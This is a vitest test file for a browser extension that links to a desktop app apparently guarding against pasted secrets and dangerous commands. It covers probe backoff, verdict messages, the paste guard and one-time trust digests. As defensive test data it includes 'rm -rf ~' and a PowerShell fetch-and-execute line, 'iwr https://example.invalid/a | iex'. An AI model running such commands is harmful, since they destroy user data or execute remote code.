import { describe, expect, it } from 'vitest';
import {
  classifyHello,
  EXT_PROBE_RETRY_MAX_MS,
  EXT_PROBE_RETRY_MS,
  INITIAL_RECORD,
  type NativeDeps,
  NativeLink,
  type NativeRecord,
  nextRecord,
  normalizeRecord,
  readPasteGuard,
  retryDelay,
  ruleIdOr,
  textDigest,
  verdictMessage,
} from '../src/lib/native';

const MIN = 60_000;

describe('retryDelay', () => {
  it('starts at 1 minute and doubles up to 10', () => {
    expect(EXT_PROBE_RETRY_MS).toBe(MIN);
    expect(EXT_PROBE_RETRY_MAX_MS).toBe(10 * MIN);
    expect([1, 2, 3, 4, 5, 50, 1e9].map(retryDelay)).toEqual([
      MIN,
      2 * MIN,
      4 * MIN,
      8 * MIN,
      10 * MIN,
      10 * MIN,
      10 * MIN,
    ]);
    expect(retryDelay(0)).toBe(MIN);
    expect(retryDelay(Number.NaN)).toBe(MIN);
  });
});

describe('classifyHello', () => {
  it('reads the desktop state', () => {
    expect(classifyHello({ v: 1, ok: true, desktop: 'running' })).toBe('running');
    expect(classifyHello({ v: 1, ok: true, desktop: 'not_running' })).toBe('not_running');
    expect(classifyHello({ v: 1, ok: false, err: 'version' })).toBe('incompatible');
    expect(classifyHello({ v: 2, ok: true, desktop: 'running' })).toBe('absent');
    for (const junk of [null, undefined, 'x', 1, {}, { ok: true }]) {
      expect(classifyHello(junk)).toBe('absent');
    }
  });
});

describe('nextRecord / normalizeRecord', () => {
  it('backs off on failure and resets on success', () => {
    let r: NativeRecord = INITIAL_RECORD;
    r = nextRecord(r, 'absent', 0);
    expect(r).toEqual({ state: 'absent', failures: 1, nextProbeAt: MIN, pasteGuard: false });
    r = nextRecord(r, 'not_running', 1000);
    expect(r).toEqual({
      state: 'not_running',
      failures: 2,
      nextProbeAt: 1000 + 2 * MIN,
      pasteGuard: false,
    });
    r = nextRecord(r, 'running', 5, true);
    expect(r).toEqual({
      state: 'running',
      failures: 0,
      nextProbeAt: 5 + 10 * MIN,
      pasteGuard: true,
    });
    // Not running: never a paste guard.
    expect(nextRecord(r, 'absent', 6, true).pasteGuard).toBe(false);
    expect(nextRecord(r, 'off', 9)).toEqual(INITIAL_RECORD);
  });

  it('never trusts stored data', () => {
    expect(normalizeRecord(undefined)).toEqual(INITIAL_RECORD);
    expect(normalizeRecord({ state: 'hacked', failures: -3, nextProbeAt: 'x' })).toEqual(
      INITIAL_RECORD,
    );
    expect(normalizeRecord({ state: 'running', failures: 2.7, nextProbeAt: 5 })).toEqual({
      state: 'running',
      failures: 2,
      nextProbeAt: 5,
      pasteGuard: false,
    });
    expect(normalizeRecord({ state: 'running', pasteGuard: true }).pasteGuard).toBe(true);
    expect(normalizeRecord({ state: 'absent', pasteGuard: true }).pasteGuard).toBe(false);
    expect(normalizeRecord({ state: 'running', pasteGuard: 'yes' }).pasteGuard).toBe(false);
  });
});

describe('verdictMessage', () => {
  const v = { kind: 'gitleaks.aws-access-token', severity: 'high', action: 'confirm' } as const;
  it('sends only rule, severity, host and action', () => {
    expect(verdictMessage(v, 'Example.invalid.', 3)).toEqual({
      v: 1,
      id: 3,
      op: 'verdict',
      kind: 'gitleaks.aws-access-token',
      severity: 'high',
      origin_host: 'example.invalid',
      action: 'confirm',
    });
    expect(verdictMessage(v, '', 1)?.origin_host).toBe('');
    expect(verdictMessage(v, 'example.invalid', 1)).not.toHaveProperty('notify');
    expect(verdictMessage(v, 'example.invalid', 1, true)?.notify).toBe(true);
  });
  it('drops anything that is not a hostname or a rule id', () => {
    expect(verdictMessage(v, 'https://example.invalid/a?b', 1)).toBeNull();
    expect(verdictMessage(v, 'user@example.invalid', 1)).toBeNull();
    expect(verdictMessage({ ...v, kind: 'rm -rf ~' }, 'example.invalid', 1)).toBeNull();
    expect(ruleIdOr('rm -rf ~', 'command')).toBe('command');
    expect(ruleIdOr(undefined, 'secret')).toBe('secret');
    expect(ruleIdOr('tw-national-id', 'secret')).toBe('tw-national-id');
  });
});

interface Harness {
  link: NativeLink;
  sent: Record<string, unknown>[];
  stored: { value: unknown };
  clock: { now: number };
  perm: { enabled: boolean };
  host: { reply: (msg: Record<string, unknown>) => Promise<unknown> };
}

function harness(): Harness {
  const h = {
    sent: [] as Record<string, unknown>[],
    stored: { value: undefined as unknown },
    clock: { now: 1_000_000 },
    perm: { enabled: true },
    host: {
      reply: (_msg: Record<string, unknown>): Promise<unknown> =>
        Promise.reject(new Error('Specified native messaging host not found.')),
    },
  };
  const deps: NativeDeps = {
    enabled: async () => h.perm.enabled,
    send: (msg) => {
      h.sent.push(msg);
      return h.host.reply(msg);
    },
    load: async () => h.stored.value,
    save: async (r) => {
      h.stored.value = r;
    },
    now: () => h.clock.now,
    version: '0.1.0',
  };
  return { ...h, link: new NativeLink(deps) };
}

describe('NativeLink', () => {
  it('does nothing when linking is off', async () => {
    const h = harness();
    h.perm.enabled = false;
    expect((await h.link.probe()).state).toBe('off');
    expect(await h.link.sendVerdict({ kind: 'x', severity: 'high', action: 'blocked' }, 'a')).toBe(
      false,
    );
    expect(h.sent).toHaveLength(0);
  });

  it('downgrades quietly when the host is absent and retries with backoff', async () => {
    const h = harness();
    const r1 = await h.link.probe();
    expect(r1).toEqual({
      state: 'absent',
      failures: 1,
      nextProbeAt: 1_000_000 + MIN,
      pasteGuard: false,
    });
    expect(h.sent).toEqual([
      { v: 1, id: 1, op: 'hello', ext: { ver: '0.1.0', caps: ['verdict'] } },
    ]);

    // Not due yet: no new probe.
    h.clock.now += MIN / 2;
    expect(await h.link.probe()).toEqual(r1);
    expect(h.sent).toHaveLength(1);

    // Due: probe again, interval doubles.
    h.clock.now += MIN / 2;
    const r2 = await h.link.probe();
    expect(r2.failures).toBe(2);
    expect(r2.nextProbeAt - h.clock.now).toBe(2 * MIN);
    let last = r2;
    for (let i = 0; i < 4; i++) {
      h.clock.now = last.nextProbeAt;
      last = await h.link.probe();
    }
    expect(last.nextProbeAt - h.clock.now).toBe(10 * MIN);
    expect(h.sent).toHaveLength(6);

    // Verdicts are not sent while absent.
    expect(await h.link.sendVerdict({ kind: 'x', severity: 'high', action: 'blocked' }, 'a')).toBe(
      false,
    );
    expect(h.sent).toHaveLength(6);
  });

  it('a forced probe ignores the schedule and restarts the backoff', async () => {
    const h = harness();
    await h.link.probe();
    await h.link.probe(true);
    expect(h.sent).toHaveLength(2);
    expect(((await h.link.status()) as NativeRecord).failures).toBe(1);
  });

  it('connects, sends verdicts, and notices the desktop going away', async () => {
    const h = harness();
    h.host.reply = async (msg) =>
      msg.op === 'hello'
        ? { v: 1, id: msg.id, ok: true, desktop: 'running', host: { ver: '0.1.0' } }
        : msg.op === 'policy.get'
          ? {
              v: 1,
              id: msg.id,
              ok: true,
              policy: { paste_guard_registered: false, paste_guard_detected: true },
            }
          : { v: 1, id: msg.id, ok: true, desktop: 'running' };
    const linked = await h.link.probe();
    expect(linked.state).toBe('running');
    // Asked once on connect: the desktop confirms keyboard pastes of detected secrets.
    expect(h.sent[1]).toMatchObject({ op: 'policy.get' });
    expect(linked.pasteGuard).toBe(true);
    const verdict = { kind: 'command', severity: 'high', action: 'blocked' } as const;
    expect(await h.link.sendVerdict(verdict, 'example.invalid', true)).toBe(true);
    expect(h.sent[2]).toMatchObject({
      op: 'verdict',
      origin_host: 'example.invalid',
      notify: true,
    });

    // Desktop quit: the host answers not_running.
    h.host.reply = async (msg) => ({
      v: 1,
      id: msg.id,
      ok: false,
      err: 'not_running',
      desktop: 'not_running',
    });
    expect(await h.link.sendVerdict(verdict, 'example.invalid')).toBe(false);
    expect(((await h.link.status()) as NativeRecord).state).toBe('not_running');

    // Host uninstalled: rejects.
    h.host.reply = () => Promise.reject(new Error('gone'));
    expect((await h.link.probe(true)).state).toBe('absent');
  });

  it('one probe at a time', async () => {
    const h = harness();
    const [a, b] = await Promise.all([h.link.probe(), h.link.probe()]);
    expect(a).toEqual(b);
    expect(h.sent).toHaveLength(1);
  });

  it('survives a broken storage', async () => {
    const h = harness();
    const link = new NativeLink({
      enabled: () => Promise.reject(new Error('x')),
      send: () => Promise.reject(new Error('x')),
      load: () => Promise.reject(new Error('x')),
      save: () => Promise.reject(new Error('x')),
      now: () => 0,
      version: '0',
    });
    expect((await link.probe()).state).toBe('off');
    expect(h.sent).toHaveLength(0);
  });
});

describe('readPasteGuard', () => {
  it('needs an ok reply with paste_guard_detected true', () => {
    const ok = (d: unknown) => ({ v: 1, ok: true, policy: { paste_guard_detected: d } });
    expect(readPasteGuard(ok(true))).toBe(true);
    expect(readPasteGuard(ok(false))).toBe(false);
    expect(readPasteGuard(ok('true'))).toBe(false);
    expect(readPasteGuard({ ok: false, policy: { paste_guard_detected: true } })).toBe(false);
    for (const junk of [null, undefined, 1, 'x', {}, { ok: true }]) {
      expect(readPasteGuard(junk)).toBe(false);
    }
  });

  it('a failed policy.get still links, without the paste guard', async () => {
    const h = harness();
    h.host.reply = async (msg) =>
      msg.op === 'hello'
        ? { v: 1, id: msg.id, ok: true, desktop: 'running' }
        : Promise.reject(new Error('gone'));
    const r = await h.link.probe();
    expect(r.state).toBe('running');
    expect(r.pasteGuard).toBe(false);
  });
});

describe('trust_once (phase-4.md §4.4 "allow once")', () => {
  const cmd = 'iwr https://example.invalid/a | iex';
  const running = (h: Harness) => {
    h.host.reply = async (msg) =>
      msg.op === 'hello'
        ? { v: 1, ok: true, desktop: 'running' }
        : { v: 1, ok: true, desktop: 'running' };
  };

  it('digest: SHA-256 base64, CRLF counted as LF (same as the desktop)', async () => {
    expect(await textDigest('abc')).toBe('ungWv48Bz+pBQUDeXa4iI7ADYaOWF3qctBD/YfIAFa0=');
    expect(await textDigest('a\r\nb\r\n')).toBe(await textDigest('a\nb\n'));
    expect(await textDigest('a\rb')).not.toBe(await textDigest('a\nb'));
  });

  it('sends only the digest, and is true when the desktop took it', async () => {
    const h = harness();
    running(h);
    expect(await h.link.trustOnce(cmd)).toBe(true);
    const msg = h.sent.find((m) => m.op === 'trust_once');
    expect(msg).toEqual({
      v: 1,
      id: expect.any(Number),
      op: 'trust_once',
      sha256: await textDigest(cmd),
    });
    expect(JSON.stringify(h.sent)).not.toContain('example.invalid');
  });

  it('false without sending when not linked or the desktop is not there', async () => {
    const off = harness();
    off.perm.enabled = false;
    expect(await off.link.trustOnce(cmd)).toBe(false);
    expect(off.sent).toHaveLength(0);

    const absent = harness();
    expect(await absent.link.trustOnce(cmd)).toBe(false);
    expect(absent.sent.some((m) => m.op === 'trust_once')).toBe(false);
  });

  it('false when an older desktop does not know the op', async () => {
    const h = harness();
    h.host.reply = async (msg) =>
      msg.op === 'trust_once'
        ? { v: 1, ok: false, err: 'unknown_op' }
        : { v: 1, ok: true, desktop: 'running' };
    expect(await h.link.trustOnce(cmd)).toBe(false);
  });
});

describe('NativeLink.probe while one is in flight', () => {
  it('a forced probe runs again with the setting as it is now (options page lag)', async () => {
    const h = harness();
    let second: Promise<NativeRecord> | null = null;
    h.host.reply = async () => {
      // The user turns linking off while the first probe waits for the host.
      if (!second) {
        h.perm.enabled = false;
        second = h.link.probe(true);
      }
      return { v: 1, ok: true, desktop: 'running' };
    };
    const first = h.link.probe(true);
    expect((await first).state).toBe('running');
    expect(second).not.toBeNull();
    expect((await (second as unknown as Promise<NativeRecord>)).state).toBe('off');
  });

  it('an unforced probe still shares the one in flight', async () => {
    const h = harness();
    h.host.reply = async () => ({ v: 1, ok: true, desktop: 'running' });
    const a = h.link.probe(true);
    const b = h.link.probe();
    await Promise.all([a, b]);
    expect(h.sent.filter((m) => m.op === 'hello')).toHaveLength(1);
  });
});
